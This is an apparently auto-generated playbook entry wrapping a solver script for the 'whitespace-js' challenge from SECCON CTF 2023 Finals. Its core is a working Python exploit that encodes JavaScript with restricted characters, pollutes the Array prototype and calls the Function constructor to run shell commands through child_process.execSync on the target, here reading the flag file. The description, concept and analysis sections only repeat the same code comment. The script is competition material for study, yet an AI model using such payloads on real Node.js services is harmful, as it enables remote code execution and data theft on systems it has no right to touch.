# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-171843B726DFC5FE`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202312_SECCON_CTF_2023_Finals/misc/whitespace-js/solver/exploit.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202312_SECCON_CTF_2023_Finals/misc/whitespace-js/solver/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

# [ ].__proto__.source = "**" # [ ].__proto__.flags = func_body # [ ].__proto__.toString = / /.toString

## Concept

# [ ].__proto__.source = "**" # [ ].__proto__.flags = func_body # [ ].__proto__.toString = / /.toString

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous

## Phases

### analysis: Review the documented script

# [ ].__proto__.source = "**" # [ ].__proto__.flags = func_body # [ ].__proto__.toString = / /.toString

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import httpx
import os

BASE_URL = os.environ["WEB_BASE_URL"]

def make_str(xs: str) -> str:
    ys = []
    for x in xs:
        if x == "(":
            ys.append(f'[][{make_str("toString")}][{make_str("toString")}]``[9+8]')
        elif x == ")":
            ys.append(f'[][{make_str("toString")}][{make_str("toString")}]``[9+9]')
        else:
            ys.append(f'"{x}"[1]')
    return "+".join(ys)

command = "cat /flag-*.txt"

func_body = f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"

lines = [
    # [ ].__proto__.source = "**"
    f'[][{make_str("__proto__")}][{make_str("source")}] = {make_str("**")}',

    # [ ].__proto__.flags = func_body
    f'[][{make_str("__proto__")}][{make_str("flags")}] = {make_str(func_body)}',

    # [ ].__proto__.toString = / /.toString
    f'[][{make_str("__proto__")}][{make_str("toString")}] = //[{make_str("toString")}]',

    # -> [].toString() === `/**/${func_body}`

    # Function` `` `
    f'[][{make_str("constructor")}][{make_str("constructor")}]````',
]
expr = ";".join(lines)

res = httpx.post(
    BASE_URL,
    json={
        "expr": expr,
    },
)
print(res.text)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202312_SECCON_CTF_2023_Finals/misc/whitespace-js/solver/exploit.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202312_SECCON_CTF_2023_Finals/misc/whitespace-js/solver/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
